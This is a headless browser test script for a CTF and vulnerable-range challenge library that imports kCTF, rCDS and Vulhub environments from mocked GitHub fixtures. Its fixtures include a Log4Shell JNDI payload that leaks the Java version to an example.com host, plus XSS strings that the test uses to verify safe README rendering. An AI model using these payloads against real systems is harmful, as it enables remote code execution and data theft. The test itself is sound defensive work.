// Headless check of the challenge library (Settings > Config file > Browse
// challenges): GitHub's API and raw file host are answered from fixtures, so
// it runs offline.
//   - a repository's challenge folders are listed (a kCTF challenge's
//     challenge/Dockerfile doesn't count twice; a lone Dockerfile does), filtered,
//     and a click fetches the folder from the raw host and imports it into the
//     config editor, with the source in its head and executables kept
//   - Folders browses the same list without more API calls
//   - a repository too big to list (truncated tree) is browsed folder by
//     folder and a folder is imported through its own tree
//   - an organization's repositories are listed and one imports whole
//   - when GitHub can't be reached directly, requests go through the site's
//     proxy; a spent allowance says when it resets and offers a token
//   - Vulhub: its catalog comes from environments.toml on the raw host (no
//     API call), filters by product, CVE and tag, shows an environment's
//     README (code, pictures from the raw host, nothing parsed as HTML) and
//     imports its compose file without the screenshots; when the API is out
//     of allowance the compose file and README still import from the raw host
//   - the catalog's entries are there, and the CTF tab links to the library
//   - the real proxy (serve.mjs) relays raw.githubusercontent.com (LIVE=1;
//     in a cloud session also set NODE_USE_ENV_PROXY=1)
//
//   node scripts/library.mjs [site-root]
import { spawn } from "node:child_process";
import { createHash } from "node:crypto";
import { mkdirSync } from "node:fs";
import { fileURLToPath } from "node:url";

const { chromium } = await import(process.env.PLAYWRIGHT_CORE ?? "playwright-core");
const port = 19000 + Math.floor(Math.random() * 1000);
const server = spawn(process.execPath, [fileURLToPath(new URL("serve.mjs", import.meta.url)), ...process.argv.slice(2)],
	{ env: { ...process.env, PORT: String(port), VIEW_PORT: "0" }, stdio: ["ignore", "pipe", "inherit"] });
await new Promise((r) => server.stdout.once("data", r));
process.on("exit", () => server.kill());
const shots = process.env.SHOT ?? "/tmp/webrange-shots/";
mkdirSync(shots, { recursive: true });

let ok = true;
const check = (label, cond, extra = "") => {
	console.log(`${cond ? "ok  " : "FAIL"} ${label}${extra ? `: ${extra}` : ""}`);
	ok &&= !!cond;
};

// --- fixtures: repositories as { path: [content, mode] } --------------------
const KCTF = `apiVersion: kctf.dev/v1
kind: Challenge
metadata:
  name: pwn-easy
spec:
  deployed: true
  network:
    public: false
`;
const KDOCKER = `FROM ubuntu:24.04 as chroot
RUN /usr/sbin/useradd --no-create-home -u 1000 user
COPY flag /
COPY chal /home/user/
FROM gcr.io/kctf-docker/challenge@sha256:738102f3144fd9cd0858b44d4f30f8f94bc73881be44aa8a2d13eee2099b9375
COPY --from=chroot / /chroot
CMD kctf_setup && kctf_drop_privs socat TCP-LISTEN:1337,reuseaddr,fork EXEC:"nsjail -- /home/user/chal"
`;
const RCDS = `name: notes
author: someone
description: Take notes.
flag: flag{notes}
containers:
  main:
    build: .
    ports: [8000]
expose:
  main:
    - target: 8000
      http: notes
`;
const REPOS = {
	"acme/ctf": {
		"README.md": ["# acme ctf\n"],
		"2024/pwn/easy/challenge.yaml": [KCTF],
		"2024/pwn/easy/challenge/Dockerfile": [KDOCKER],
		"2024/pwn/easy/challenge/flag": ["CTF{easy}\n"],
		"2024/pwn/easy/challenge/chal": ["\u007fELF chal", "100755"],
		"2024/web/notes/challenge.yaml": [RCDS],
		"2024/web/notes/Dockerfile": ["FROM python:3.12-alpine\nCOPY app.py /app.py\nCMD python3 /app.py\n"],
		"2024/web/notes/app.py": ["print('hi')\n"],
		"2024/misc/handout/Dockerfile": ["FROM alpine:3.20\nCMD sh\n"],
		"2024/misc/handout/notes.txt": ["just files\n"],
	},
	"acme/range-one": {
		"docker-compose.yml": ["services:\n  a:\n    image: alpine:3.20\n    command: sleep infinity\n"],
	},
};
const VULHUB_TOML = `tags = [
    # Vulnerability type
    "RCE", "SQL Injection",
    "Webserver", # Application type
]

[[environment]]
name = "Apache Log4j2 Lookup JNDI Injection"
cve = ["CVE-2021-44228"]
app = "Apache Log4j"
path = "log4j/CVE-2021-44228"
dockerfile = {"vulhub/solr:8.11.0" = "base/solr/8.11.0"}
tags = ["RCE"]

[[environment]]
name = "Nginx Filename Logic Vulnerability"
cve = ["CVE-2013-4547", "CVE-2013-0000"]
app = "Nginx"
path = "nginx/CVE-2013-4547"
dockerfile = {}
tags = ["Webserver", "Path Traversal"]
`;
const LOG4J_README = `# Apache Log4j2 lookup feature JNDI injection (CVE-2021-44228)

[中文版本(Chinese version)](README.zh-cn.md)

Apache Log4j 2 is an **upgrade** to Log4j. See https://logging.apache.org/log4j/2.x/security.html

## Exploit

Put the payload \`\${jndi:dns://\${sys:java.version}.example.com}\` in the action:

\`\`\`
GET /solr/admin/cores?action=\${jndi:ldap://\${sys:java.version}.example.com} HTTP/1.1
Host: your-ip:8983
\`\`\`

![](1.png)

- one <script>alert(1)</script>
- [two](javascript:alert(1))
`;
REPOS["vulhub/vulhub"] = {
	"environments.toml": [VULHUB_TOML],
	"README.md": ["# Vulhub\n"],
	"log4j/CVE-2021-44228/docker-compose.yml": ["version: '2'\nservices:\n solr:\n   image: vulhub/solr:8.11.0\n   ports:\n    - \"8983:8983\"\n    - \"5005:5005\"\n"],
	"log4j/CVE-2021-44228/README.md": [LOG4J_README],
	"log4j/CVE-2021-44228/README.zh-cn.md": ["# Apache Log4j2 JNDI 注入漏洞\n\n中文\n"],
	"log4j/CVE-2021-44228/1.png": ["\u0089PNG fake"],
	"nginx/CVE-2013-4547/docker-compose.yml": ["services:\n  nginx:\n    image: vulhub/nginx:1.4.2\n    volumes:\n      - ./www:/usr/share/nginx/html\n"],
	"nginx/CVE-2013-4547/www/index.html": ["<h1>hi</h1>\n"],
	"nginx/CVE-2013-4547/README.md": ["# Nginx\n"],
};

REPOS["acme/vulhub"] = REPOS["vulhub/vulhub"];

// The big one: its full listing is truncated, so it's browsed by folder.
REPOS["acme/big"] = Object.fromEntries(Object.entries(REPOS["acme/ctf"]).map(([p, v]) => [p.replace(/^2024\//, "ctfs/acme/"), v]));

// LIVE=1: google/kctf's real challenge templates, fetched now from the raw host, stand in for the repository.
const KCTF_TEMPLATES = { pwn: ["README.md", "challenge.yaml", "challenge/Dockerfile", "challenge/Makefile", "challenge/chal.c", "challenge/flag", "challenge/nsjail.cfg",
	"healthcheck/Dockerfile", "healthcheck/README.md", ["healthcheck/healthcheck.py", "100755"], ["healthcheck/healthcheck_loop.sh", "100755"], ["healthcheck/healthz_webserver.py", "100755"]],
	"xss-bot": ["README.md", "challenge.yaml", "challenge/Dockerfile", ["challenge/bot.js", "100755"], "challenge/cookie", "healthcheck/Dockerfile"] };
if (process.env.LIVE) {
	REPOS["google/kctf"] = {};
	for (const [t, files] of Object.entries(KCTF_TEMPLATES)) for (const f of files) {
		const [name, mode] = Array.isArray(f) ? f : [f];
		const path = `dist/challenge-templates/${t}/${name}`;
		const res = await fetch(`https://raw.githubusercontent.com/google/kctf/v1/${path}`);
		if (!res.ok) throw new Error(`${path}: HTTP ${res.status}`);
		REPOS["google/kctf"][path] = [await res.text(), mode];
	}
}

const sha = (s) => createHash("sha1").update(s).digest("hex");
function treeOf(repo, root = "") {
	const files = REPOS[repo], dirs = new Set(), tree = [];
	for (const [p, [c, mode]] of Object.entries(files)) {
		if (root && !p.startsWith(root + "/")) continue;
		const rel = root ? p.slice(root.length + 1) : p;
		const segs = rel.split("/");
		for (let i = 1; i < segs.length; i++) dirs.add(segs.slice(0, i).join("/"));
		tree.push({ path: rel, type: "blob", mode: mode ?? "100644", size: Buffer.byteLength(c), sha: sha(p) });
	}
	for (const d of dirs) tree.push({ path: d, type: "tree", mode: "040000", sha: sha(`${repo}:${root ? `${root}/` : ""}${d}`) });
	return tree.sort((a, b) => a.path.localeCompare(b.path));
}
const treeShas = new Map();
const api = { calls: [], viaProxy: [] };
let blockDirect = false, rateLimited = false, apiLimited = false;

function answerApi(path) {
	let m;
	if ((m = /^repos\/([^/]+\/[^/]+)\/git\/trees\/([^?]+)(\?.*)?$/.exec(path))) {
		const [, repo, ref] = m;
		if (treeShas.has(ref)) return { sha: ref, tree: treeOf(...treeShas.get(ref)), truncated: false };
		if (!REPOS[repo]) return null;
		const tree = treeOf(repo);
		if (repo === "acme/big") return { sha: "x", tree: tree.slice(0, 3), truncated: true };
		return { sha: "x", tree, truncated: false };
	}
	if ((m = /^repos\/([^/]+\/[^/]+)\/contents\/?([^?]*)(\?.*)?$/.exec(path))) {
		const [, repo, dir] = m;
		const files = REPOS[repo];
		if (!files) return null;
		const pre = dir ? `${decodeURIComponent(dir)}/` : "";
		const seen = new Map();
		for (const [p, [c]] of Object.entries(files)) {
			if (!p.startsWith(pre)) continue;
			const rest = p.slice(pre.length), name = rest.split("/")[0], isDir = rest.includes("/");
			const full = pre + name;
			if (isDir) {
				const s = sha(`${repo}:${full}`);
				treeShas.set(s, [repo, full]);
				seen.set(name, { name, path: full, type: "dir", size: 0, sha: s });
			} else seen.set(name, { name, path: full, type: "file", size: Buffer.byteLength(c), sha: sha(p) });
		}
		return seen.size ? [...seen.values()] : null;
	}
	if ((m = /^users\/([^/]+)\/repos/.exec(path))) {
		return Object.keys(REPOS).filter((r) => r.startsWith(`${m[1]}/`)).map((r) => ({ name: r.split("/")[1], owner: { login: m[1] }, default_branch: "main", description: `the ${r} repo` }));
	}
	return null;
}

const CORS = { "access-control-allow-origin": "*", "access-control-expose-headers": "x-ratelimit-remaining, x-ratelimit-reset" };
async function github(route, proxied) {
	const u = new URL(route.request().url());
	const rest = proxied ? u.pathname.replace(/^\/_registry\//, "") + u.search : u.host + u.pathname + u.search;
	const host = rest.split("/")[0], path = rest.slice(host.length + 1);
	if (route.request().method() === "OPTIONS") return route.fulfill({ status: 204, headers: { ...CORS, "access-control-allow-headers": "authorization, accept" } });
	if (!proxied && blockDirect) return route.abort("blockedbyclient");
	if (rateLimited || apiLimited && host === "api.github.com") return route.fulfill({ status: 403, headers: { ...CORS, "x-ratelimit-remaining": "0", "x-ratelimit-reset": String(Math.floor(Date.now() / 1000) + 1800), "content-type": "application/json" }, body: '{"message":"API rate limit exceeded"}' });
	(proxied ? api.viaProxy : api.calls).push(`${host}/${path}`);
	if (host === "api.github.com") {
		const body = answerApi(path);
		if (body == null) return route.fulfill({ status: 404, headers: CORS, contentType: "application/json", body: '{"message":"Not Found"}' });
		return route.fulfill({ status: 200, headers: { ...CORS, "x-ratelimit-remaining": "59" }, contentType: "application/json", body: JSON.stringify(body) });
	}
	if (host === "raw.githubusercontent.com") {
		const [owner, repo, ref, ...p] = path.split("?")[0].split("/").map(decodeURIComponent);
		const f = REPOS[`${owner}/${repo}`]?.[p.join("/")];
		if (!f || ref !== "HEAD" && ref !== "main") return route.fulfill({ status: 404, headers: CORS, body: "404: Not Found" });
		return route.fulfill({ status: 200, headers: CORS, contentType: "text/plain", body: f[0] });
	}
	return route.fulfill({ status: 403, headers: CORS, body: "no" });
}

const browser = await chromium.launch({ executablePath: process.env.CHROME ?? undefined, headless: true });
const page = await browser.newPage({ viewport: { width: 1400, height: 900 } });
page.on("pageerror", (e) => console.log("[pageerror]", e.message));
await page.route(/^https:\/\/(api\.github\.com|raw\.githubusercontent\.com)\//, (r) => github(r, false));
await page.route(/\/_registry\/(api\.github\.com|raw\.githubusercontent\.com)\//, (r) => github(r, true));

await page.goto(`http://localhost:${port}/`);
await page.click("#settings");
await page.click("dialog nav [data-section=config]");
await page.waitForSelector("dialog .cm-content");
await page.click("dialog .configview button:has-text('Browse challenges')");
await page.waitForSelector("dialog .library");
const sources = await page.$$eval("dialog .library .sources li button strong", (els) => els.map((e) => e.textContent));
check("catalog lists the repositories", ["Google CTF", "kCTF templates", "redpwnCTF 2021", "TJCTF 2024", "CyberRangeCZ library", "Vulhub", "CTF Archives"].every((t) => sources.includes(t)), sources.join(", "));

let r;
const open = async (text) => {
	await page.fill("dialog .library .custom input", text);
	await page.click("dialog .library .custom button");
	await page.waitForFunction(() => { const l = document.querySelector("dialog .library .listing"); return l && !/Listing|Opening/.test(l.querySelector(".status")?.textContent ?? ""); });
};
const rows = () => page.$$eval("dialog .library .items li > button", (els) => els.map((e) => e.dataset.path));
const yaml = () => page.evaluate(() => window.webrange.settings.yaml);
const waitImported = () => page.waitForFunction(() => document.querySelector("dialog .imported") && !document.querySelector("dialog .library"), null, { timeout: 15000 });

if (process.env.LIVE) {
	await page.click("dialog .library .sources button[data-source='kCTF templates']");
	await page.waitForSelector("dialog .library .items button[data-path]");
	r = await rows();
	check("LIVE kCTF templates: listed from the catalog entry's folder", JSON.stringify(r) === JSON.stringify(["dist/challenge-templates/pwn", "dist/challenge-templates/xss-bot"]), JSON.stringify(r));
	await page.click("dialog .library .items button[data-path='dist/challenge-templates/pwn']");
	await waitImported();
	const y = await yaml();
	check("LIVE kCTF pwn template imports", /# Imported from kCTF/.test(y) && /name: pwn/.test(y) && (await page.evaluate(() => window.webrange.settings.parsed.problems.filter((p) => p.severity === "error").length)) === 0, y.slice(0, 600));
	await page.click("dialog .configview button:has-text('Browse challenges')");
}

// --- a repository's challenge list --------------------------------------------
await open("https://github.com/acme/ctf");
r = await rows();
check("challenge folders listed (kCTF once, rCDS, lone Dockerfile)", JSON.stringify(r) === JSON.stringify(["2024/misc/handout", "2024/pwn/easy", "2024/web/notes"]), JSON.stringify(r));
check("listing took one API call", api.calls.filter((c) => c.startsWith("api.github.com/repos/acme/ctf/")).length === 1, JSON.stringify(api.calls));
await page.fill("dialog .library .filter", "pwn");
r = await rows();
check("filter narrows the list", JSON.stringify(r) === JSON.stringify(["2024/pwn/easy"]), JSON.stringify(r));
await page.screenshot({ path: `${shots}library-list.png` });
await page.click("dialog .library .items button[data-path='2024/pwn/easy']");
await waitImported();
let y = await yaml();
check("kCTF challenge imported into the editor", /^# Source: acme\/ctf\/2024\/pwn\/easy \(https:\/\/github.com\/acme\/ctf\/tree\/HEAD\/2024\/pwn\/easy\)/.test(y) && /# Imported from kCTF/.test(y) && /pwn-easy/.test(y), y.slice(0, 300));
let spec = await page.evaluate(() => window.webrange.settings.parsed.spec);
const chal = spec?.boxes?.find((b) => b.name === "pwn-easy")?.build?.context?.find((f) => f.path === "chal");
check("executable bit from the tree kept", chal?.mode === "755", JSON.stringify(chal));
check("imported config has no errors", (await page.evaluate(() => window.webrange.settings.parsed.problems.filter((p) => p.severity === "error").length)) === 0);
check("banner names the source", /Imported acme\/ctf\/2024\/pwn\/easy from kCTF/.test(await page.textContent("dialog .imported")));
check("files came from the raw host", api.calls.some((c) => c === "raw.githubusercontent.com/acme/ctf/HEAD/2024/pwn/easy/challenge/chal"), JSON.stringify(api.calls));
await page.screenshot({ path: `${shots}library-imported.png` });

// Back in: the listing is still there; Folders costs no API call.
await page.click("dialog .configview button:has-text('Browse challenges')");
await page.waitForSelector("dialog .library .items");
const before = api.calls.length;
await page.click("dialog .library button:has-text('Folders')");
await page.waitForSelector("dialog .library .crumbs");
await page.click("dialog .library .items.dirs button[data-path='2024']");
await page.click("dialog .library .items.dirs button[data-path='2024/web']");
await page.click("dialog .library .items.dirs button[data-path='2024/web/notes']");
await page.waitForSelector("dialog .library .here.found");
check("folder browsing from the full list: no API calls", api.calls.length === before, JSON.stringify(api.calls.slice(before)));
await page.click("dialog .library .here button:has-text('Import this folder')");
await waitImported();
y = await yaml();
check("rCDS folder imported", /# Imported from rCDS/.test(y) && /notes/.test(y), y.slice(0, 200));

// --- a truncated repository, folder by folder ---------------------------------
await page.click("dialog .configview button:has-text('Browse challenges')");
await open("acme/big");
check("truncated listing opens as folders", await page.isVisible("dialog .library .crumbs"));
await page.click("dialog .library .items.dirs button[data-path='ctfs']");
await page.waitForSelector("dialog .library .items.dirs button[data-path='ctfs/acme']");
await page.click("dialog .library .items.dirs button[data-path='ctfs/acme']");
await page.waitForSelector("dialog .library .items.dirs button[data-path='ctfs/acme/pwn']");
await page.click("dialog .library .items.dirs button[data-path='ctfs/acme/pwn']");
await page.waitForSelector("dialog .library .items.dirs button[data-path='ctfs/acme/pwn/easy']");
await page.click("dialog .library .items.dirs button[data-path='ctfs/acme/pwn/easy']");
await page.waitForSelector("dialog .library .here.found");
await page.screenshot({ path: `${shots}library-folders.png` });
await page.click("dialog .library .here button:has-text('Import this folder')");
await waitImported();
y = await yaml();
check("truncated repo: folder imported through its own tree", /# Imported from kCTF/.test(y) && /acme\/big\/ctfs\/acme\/pwn\/easy/.test(y), y.slice(0, 200));
check("…using that folder's tree sha", api.calls.some((c) => /git\/trees\/[0-9a-f]{40}\?recursive=1$/.test(c)), JSON.stringify(api.calls.filter((c) => c.includes("trees"))));

// --- through the proxy, and a spent allowance --------------------------------
await page.click("dialog .configview button:has-text('Browse challenges')");
blockDirect = true;
await open("acme/range-one");
r = await rows();
check("direct blocked: listed through the site's proxy", JSON.stringify(r) === JSON.stringify([""]) && api.viaProxy.some((c) => c.startsWith("api.github.com/repos/acme/range-one/git/trees")), JSON.stringify({ r, p: api.viaProxy }));
await page.click("dialog .library .items button[data-path='']");
await waitImported();
check("…and its files fetched through the proxy", /# Imported from docker-compose/.test(await yaml()) && api.viaProxy.some((c) => c.startsWith("raw.githubusercontent.com/acme/range-one/")));
blockDirect = false;
rateLimited = true;
await page.click("dialog .configview button:has-text('Browse challenges')");
await open("acme/other");
const err = await page.textContent("dialog .library .status.bad").catch(() => "");
check("rate limit: says when, offers a token", /60 requests an hour is used up until/.test(err) && /token/.test(err), err);
rateLimited = false;
await page.fill("dialog .library .custom input", "not a repo");
await page.click("dialog .library .custom button");
check("a bad source says so", /isn't a GitHub repository/.test(await page.textContent("dialog .library .status.bad")));

// --- an organization's repositories -------------------------------------------
await page.evaluate(async () => {
	const { LIBRARY } = await import("/src/import/library.js");
	LIBRARY.push({ title: "Acme ranges", org: "acme", match: "^range-", formats: "docker-compose", about: "test" });
});
await page.evaluate(() => { const s = window.webrange.settings; s.challengeLibrary = null; s.browsing = false; s.render(); });
await page.click("dialog .configview button:has-text('Browse challenges')");
await page.click("dialog .library .sources button[data-source='Acme ranges']");
await page.waitForSelector("dialog .library .items button[data-path='range-one']");
check("organization: matching repositories listed", JSON.stringify(await rows()) === JSON.stringify(["range-one"]));
await page.click("dialog .library .items button[data-path='range-one']");
await waitImported();
check("organization: a repository imports whole", /# Source: acme\/range-one/.test(await yaml()));

// --- Vulhub -------------------------------------------------------------------
await page.evaluate(() => { const s = window.webrange.settings; s.challengeLibrary = null; s.browsing = false; s.render(); });
await page.click("dialog .configview button:has-text('Browse challenges')");
let apiBefore = api.calls.filter((c) => c.startsWith("api.github.com/")).length;
await page.click("dialog .library .sources button[data-source='Vulhub']");
await page.waitForSelector("dialog .library .items.vulhub button[data-path]");
r = await rows();
check("Vulhub: environments listed from environments.toml", JSON.stringify(r) === JSON.stringify(["log4j/CVE-2021-44228", "nginx/CVE-2013-4547"]), JSON.stringify(r));
check("…with no API call", api.calls.filter((c) => c.startsWith("api.github.com/")).length === apiBefore && api.calls.includes("raw.githubusercontent.com/vulhub/vulhub/HEAD/environments.toml"));
await page.fill("dialog .library .filter", "2013-4547");
check("Vulhub: filter by CVE", JSON.stringify(await rows()) === JSON.stringify(["nginx/CVE-2013-4547"]));
await page.fill("dialog .library .filter", "log4j");
check("Vulhub: filter by product", JSON.stringify(await rows()) === JSON.stringify(["log4j/CVE-2021-44228"]));
await page.fill("dialog .library .filter", "");
await page.selectOption("dialog .library select.tag", "Webserver");
check("Vulhub: filter by tag", JSON.stringify(await rows()) === JSON.stringify(["nginx/CVE-2013-4547"]));
await page.selectOption("dialog .library select.tag", "");
await page.screenshot({ path: `${shots}library-vulhub.png` });
await page.click("dialog .library .items button[data-path='log4j/CVE-2021-44228']");
await page.waitForSelector("dialog .library .readme h3");
const readme = await page.evaluate(() => {
	const el = document.querySelector("dialog .library .readme");
	return { h: el.querySelector("h3")?.textContent, pre: el.querySelector("pre")?.textContent, img: el.querySelector("img")?.getAttribute("src"),
		scripts: el.querySelectorAll("script").length, js: [...el.querySelectorAll("a")].some((a) => /^javascript:/i.test(a.getAttribute("href") ?? "")),
		zh: el.querySelector("a")?.getAttribute("href"), strong: el.querySelector("strong")?.textContent, text: el.textContent };
});
check("Vulhub: README rendered", readme.h === "Apache Log4j2 lookup feature JNDI injection (CVE-2021-44228)" && /GET \/solr\/admin\/cores\?action=\$\{jndi:ldap/.test(readme.pre) && readme.strong === "upgrade", JSON.stringify(readme));
check("…pictures from the raw host, links to GitHub", readme.img === "https://raw.githubusercontent.com/vulhub/vulhub/HEAD/log4j/CVE-2021-44228/1.png" && readme.zh === "https://github.com/vulhub/vulhub/blob/HEAD/log4j/CVE-2021-44228/README.zh-cn.md", JSON.stringify(readme));
check("…and no HTML or javascript: links from it", readme.scripts === 0 && !readme.js && /<script>alert\(1\)<\/script>/.test(readme.text));
await page.screenshot({ path: `${shots}library-vulhub-readme.png` });
await page.click("dialog .library .envbar button:has-text('中文')");
await page.waitForFunction(() => /JNDI 注入/.test(document.querySelector("dialog .library .readme h3")?.textContent ?? ""));
check("Vulhub: Chinese README on request", true);
await page.click("dialog .library .envbar button:has-text('English')");
await page.waitForFunction(() => /lookup feature/.test(document.querySelector("dialog .library .readme h3")?.textContent ?? ""));
await page.click("dialog .library .envbar button:has-text('Import')");
await waitImported();
y = await yaml();
check("Vulhub: environment imported", /# Source: vulhub\/vulhub\/log4j\/CVE-2021-44228/.test(y) && /# Imported from docker-compose/.test(y) && /image: vulhub\/solr:8\.11\.0/.test(y), y.slice(0, 500));
const fetched = api.calls.slice(api.calls.findIndex((c) => c.startsWith("api.github.com/repos/vulhub/vulhub/git/trees/")));
check("…without its screenshots", fetched.some((c) => c.endsWith("/docker-compose.yml")) && !fetched.some((c) => c.endsWith("/1.png")), JSON.stringify(fetched));
check("…and with no errors", (await page.evaluate(() => window.webrange.settings.parsed.problems.filter((p) => p.severity === "error").length)) === 0);
const imported = await page.evaluate(() => window.webrange.settings.parsed.spec.readme ?? "");
check("…with its README as readme:, pictures from the raw host, links to GitHub", /^# Apache Log4j2 lookup feature JNDI injection/.test(imported)
	&& imported.includes("![](https://raw.githubusercontent.com/vulhub/vulhub/HEAD/log4j/CVE-2021-44228/1.png)")
	&& imported.includes("(https://github.com/vulhub/vulhub/blob/HEAD/log4j/CVE-2021-44228/README.zh-cn.md)")
	&& imported.includes("[two](javascript:alert(1))") && /\nreadme: \|/.test(y), imported.slice(0, 400));
await page.click("dialog nav [data-section=readme]");
check("…shown in Settings > README", (await page.locator("dialog .readmeview textarea").inputValue()) === imported
	&& (await page.getAttribute("dialog .readmeview .preview img", "src")) === "https://raw.githubusercontent.com/vulhub/vulhub/HEAD/log4j/CVE-2021-44228/1.png");
await page.click("dialog nav [data-section=config]");
// Back to the list: filter kept. The API's allowance spent: compose + README from the raw host.
await page.click("dialog .configview button:has-text('Browse challenges')");
await page.waitForSelector("dialog .library .readme");
await page.click("dialog .library .head .back");
await page.waitForSelector("dialog .library .items.vulhub");
check("Vulhub: back to the list", JSON.stringify(await rows()) === JSON.stringify(["log4j/CVE-2021-44228", "nginx/CVE-2013-4547"]));
// A copy of Vulhub whose listing isn't cached, with the API's allowance spent.
apiLimited = true;
await page.evaluate(async () => {
	const { LIBRARY } = await import("/src/import/library.js");
	LIBRARY.push({ title: "Vulhub copy", vulhub: "acme/vulhub", formats: "docker-compose", about: "test" });
	const s = window.webrange.settings; s.challengeLibrary = null; s.browsing = false; s.render();
});
await page.click("dialog .configview button:has-text('Browse challenges')");
await page.click("dialog .library .sources button[data-source='Vulhub copy']");
await page.click("dialog .library .items button[data-path='nginx/CVE-2013-4547']");
await page.waitForSelector("dialog .library .readme h3");
await page.click("dialog .library .envbar button:has-text('Import')");
await waitImported();
y = await yaml();
const banner = await page.textContent("dialog .imported");
check("Vulhub without API allowance: compose imported from the raw host", /image: vulhub\/nginx:1\.4\.2/.test(y) && /Only docker-compose\.yml and README\.md were fetched/.test(banner), banner);
apiLimited = false;

// --- the CTF tab links here ---------------------------------------------------
await page.click("dialog nav [data-section=ctf]");
await page.click("dialog button.link:has-text('browse ready-made challenges')");
check("CTF tab opens the library", await page.isVisible("dialog .library"));
await page.click("dialog .library .head .x");
check("× goes back to the editor", await page.isVisible("dialog .configview .cm-content"));

// --- the real proxy relays GitHub's raw host ----------------------------------
if (process.env.LIVE) {
	const { parseToml } = await import("../src/import/vulhub.js");
	const live = await fetch("https://raw.githubusercontent.com/vulhub/vulhub/HEAD/environments.toml");
	const envs = live.ok ? parseToml(await live.text()).environment : [];
	check("LIVE Vulhub's environments.toml parses", envs?.length > 250 && envs.every((e) => e.path && e.name), `${live.status} ${envs?.length}`);
	const res = await fetch(`http://localhost:${port}/_registry/raw.githubusercontent.com/google/kctf/v1/dist/challenge-templates/pwn/challenge.yaml`);
	const t = await res.text();
	check("serve.mjs proxy relays raw.githubusercontent.com with CORS", res.ok && /kind: Challenge/.test(t) && res.headers.get("access-control-allow-origin") === "*", `${res.status} ${t.slice(0, 80)}`);
	const bad = await fetch(`http://localhost:${port}/_registry/example.com/`);
	check("…and still refuses other hosts", bad.status === 403);
}

await browser.close();
console.log(ok ? "PASS" : "FAILED");
process.exit(ok ? 0 : 1);
